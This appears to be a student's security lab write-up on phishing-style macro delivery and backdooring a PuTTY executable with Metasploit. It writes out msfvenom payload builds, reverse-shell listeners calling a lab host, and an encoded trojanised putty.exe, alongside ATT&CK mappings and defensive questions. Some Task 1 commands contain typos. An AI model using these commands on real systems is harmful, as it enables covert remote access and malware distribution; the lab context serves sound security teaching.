## Overview

After this lab I will be able to:

Create and embed malicious macros into Microsoft Office documents to deliver payloads
Backdoor legitimate Windows executables to maintain covert access
Use stolen credentials with Metasploit's PSExec module to gain remote access
Enumerate a compromised host using Meterpreter and identify valuable information for lateral movement
Establish initial access via Remote Desktop Protocol (RDP) using compromised credentials
Document each technique with screen recordings, command output, and explanations of attacker value



## Task 1


Commands:

```
# Makes the rat
msfvenom -p windows/meterpreter/reverse_http LHOST=10.0.17.36 LPORT=8008 -f exe > RAT.exe

# Sets up listener for the RAT
msfconsole -q
use exploit/multi/hadler
set paylods windows/meterpreter/reverse_http
set LHOST 10.0.17.36
set LPORT 8008
exploit -j
```

Video:

https://github.com/user-attachments/assets/1b89bbce-91ec-4947-adc9-0371facc45c3

how this macro achieves code execution

The AutoOpen name first tells Microsoft Word to run the macro when a document is open, when the macro runs it then downloads RAT.exe from the kali machine, and saves it to the document folder and then launches the RAT.exe file.

MITRE ATT&CK technique ID:

It has multiple!

T1566.001 -- Phishing: Spearphishing Attachment (the malicious Word doc as the delivery method)

T1204.002 -- User Execution: Malicious File (when the user opens the doc)

T1059.005 -- Command and Scripting Interpreter: Visual Basic ( The VBA maco itself is the code being executed

T1105 -- Ingress Tool Transfer ( downloading RAT.exe from the remote IP)


### Questions

**Why is the "AutoOpen" macro name significant?**

It tells Microsoft Word to run the code automatically the moment a document is opened, without having the need for any manual clicks or keyboard shortcuts

**What defensive measures can organizations implement to block macro-based attacks?**

The best way that I found is to set up organization wide group policies to disable all macros automatically across office applications and only allowing execution when it is strictly required

## Task 2

```
# Downloads putty
wget http://the.earth.li/~sgtatham/putty/latest/x86/putty.exe

# Creates the Payload
msfvenom -a x86 --platform windows -x putty.exe -k -p windows/meterpreter/reverse_tcp lhost=10.0.17.36 lport=8009 -e x86/shikata_ga_nai -i 3 -b "\x00" -f exe -o puttyX.exe

# Sets up listener
msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.17.36
set LPORT 8009
exploit -j

```
Video:

https://github.com/user-attachments/assets/bb568840-ef6f-4fdb-8b88-a2202586ff5e


More info:

https://www.offsec.com/metasploit-unleashed/backdooring-exe-files/

### Questions

**Why is it difficult for antivirus software to detect backdoored executables? **

**How could an attacker distribute a backdoored executable at scale?**

**What is the risk of using unsigned or unverified software from third-party sources?**

